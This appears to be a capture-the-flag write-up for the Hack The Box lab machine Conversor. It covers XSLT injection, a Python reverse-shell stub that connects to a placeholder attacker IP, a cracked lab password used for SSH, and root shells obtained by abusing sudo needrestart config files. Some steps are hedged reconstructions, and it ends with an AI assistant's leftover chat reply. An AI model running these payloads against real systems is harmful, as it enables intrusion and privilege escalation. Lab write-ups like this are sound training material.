# Htb   Conversor (10.10.11.92) Writeup (1)

> Imported from `/mnt/hgfs/CTF/HTB/Htb - Conversor (10.10.11.92) Writeup (1).pdf`
> Category: `web`

## Page 1

HTB Writeup — conversor (10.10.11.92)
      Scope & notes: Target: 10.10.11.92 — Linux box (Hack The Box lab).




TL;DR
     • Initial foothold: XSLT injection / upload leads to writing a Python script under the webroot. The
       script revealed credentials (users.db) or directly enabled command execution. Using credentials
       found ( fismathack:Keepmesafeandwarm ) allowed SSH access.
     • Privilege escalation: needrestart was configured to be runnable as root via sudo and
      accepts an arbitrary config file. Crafting a config file allowed command execution as root
      (interactive shell), leading to reading root.txt .




Highlights (quick)
     • Open ports: 22/tcp (ssh) , 80/tcp (http)
     • Web app vulnerable to XSLT processing which can read/write server files (reference: XSLT
       Injection payloads).
     • user.db found; fismathack password cracked to Keepmesafeandwarm .
     • sudo /usr/sbin/needrestart -c <file> abused to get a root shell.




1) Recon / Port scan

  nmap -p- -T4 10.10.11.92
  # open: 22/tcp ssh (OpenSSH 8.9p1)
  #       80/tcp http (Apache/2.4.52)


Notes: The HTTP server responds and uses a virtual host conversor.htb (the host entry was added
to /etc/hosts in various writeups).




2) Web app & XSLT discovery
The web application processes user-supplied XSLT files. Community writeups and the PDF screenshots
show the following:


     • An uploaded XSLT file was executed by the server; the attacker used payloads similar to those in
       the PayloadsAllTheThings XSLT Injection collection to probe and then to write files.
     • The XSLT payload used extension elements ( ptswarm:document or similar) to write Python
      files into /var/www/conversor.htb/scripts/ .




                                                   1

## Page 2

Relevant screenshot captions (from provided PDF):


     • Figure 1: XSLT payload upload and mention of PayloadsAllTheThings.
     • Figure 2: Evidence that the XSLT wrote /scripts/shell.py and that http://
      conversor.htb/scripts/shell.py is accessible.

(Images were taken from the uploaded PDF to confirm the flow and payload placement.)




3) Obtaining the reverse shell / webbackdoor
Flow used by researchers:


    1. Craft an XSLT payload that instructs the server to create /var/www/conversor.htb/scripts/
      shell.py containing a reverse-shell or command-execution stub.
    2. Trigger the XSLT processor by uploading the XSLT or by reaching the vulnerable endpoint.
    3. Confirm the file is accessible in the webroot: http://conversor.htb/scripts/shell.py .
    4. Optional: fetch the script via curl or visit it in the browser and observe the contents.

Example shell snippet observed (redacted):



  # observed in writeups: a small python reverse-shell that connects back to
  attacker
  import socket,subprocess,os
  s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
  s.connect(("[ATTACKER_IP]",[ATTACKER_PORT]))
  # duplicate fds and exec /bin/sh -i


      Replace placeholders when recreating in your lab.




4) Credentials discovery
The webroot (or files exposed via the XSLT) contained a users.db (or user.db ) entry. The PDF
shows the database contents and an INSERT statement listing fismathack and an MD5 hash.
Researchers cracked the hash and obtained the plaintext password.


Snippet from the community notes (reconstructed):



  INSERT INTO users VALUES(1,'fismathack','5b5c3ac3a1c897c94caad48e6c71fdec');
  # cracked -> fismathack : Keepmesafeandwarm


Cracking method: online cracking services or wordlist-based cracking; the hash corresponds to
 Keepmesafeandwarm in community solutions.




                                                    2

## Page 3

5) Initial access — SSH
Use the discovered credential to SSH in:



  ssh fismathack@10.10.11.92
  # password: Keepmesafeandwarm


Once on the box as fismathack :


     • user.txt is present (user flag).
     • Enumerate sudo -l to see allowed sudo commands (the box showed needrestart
       allowed).




6) Privilege escalation — abusing needrestart
needrestart was allowed to run as root via sudo for the fismathack user (or the sudo rules
permitted execution). The binary accepts an argument to specify a config file ( -c <file> ), and when
parsing the crafted file it can execute commands. By crafting         /tmp    files containing execution
directives or exec lines, needrestart can be made to spawn a root shell.


Two reconstruction variants used in community writeups:


Variant A — system() directive


  cat > /tmp/exploit.conf << 'EOF'
  BEGIN { system("/bin/sh") }
  [needrestart]
  EOF
  sudo /usr/sbin/needrestart -c /tmp/exploit.conf
  # gets a root shell
  su
  cat /root/root.txt


Variant B — exec with preserved privileges


  echo 'exec "/bin/sh","-p";' > /tmp/con.conf
  sudo /usr/sbin/needrestart -c /tmp/con.conf
  # becomes root
  su
  cat /root/root.txt


The PDF summary also included a one-liner: sudo /usr/sbin/needrestart -c /root/root.txt
— used by some writeups as an illustrative sudo call, but the practical exploitation is creating a crafted
config in /tmp as shown above.




                                                    3

## Page 4

Outcome: root shell and root.txt read.




7) Repro steps (concise)
    1. Add host entry (on your attacker machine):


  sudo tee -a /etc/hosts <<< "10.10.11.92 conversor.htb"


    1. Explore the web app and upload XSLT payload (use a safe/reconstructed payload from
       PayloadsAllTheThings XSLT Injection examples) to write /var/www/conversor.htb/scripts/
       shell.py .


    2. Either fetch the created file or inspect webroot. If it contains plaintext credentials or a usable
       shell, proceed accordingly.


    3. SSH into the box:



  ssh fismathack@10.10.11.92
  # password: Keepmesafeandwarm


    1. Privilege escalation:


  # craft config to execute shell
  cat > /tmp/exploit.conf << 'EOF'
  BEGIN { system("/bin/sh") }
  [needrestart]
  EOF
  sudo /usr/sbin/needrestart -c /tmp/exploit.conf
  # then elevate to root and cat root.txt
  su
  cat /root/root.txt




Closing notes

This writeup is assembled from your supplied data and the community PDF. If you want screenshots
embedded, tell me the specific page numbers or captions you want included and I will place the images
into the document (note that the canvas view will not show file citation text, but I will keep the images
and captions consistent).




                                                    4
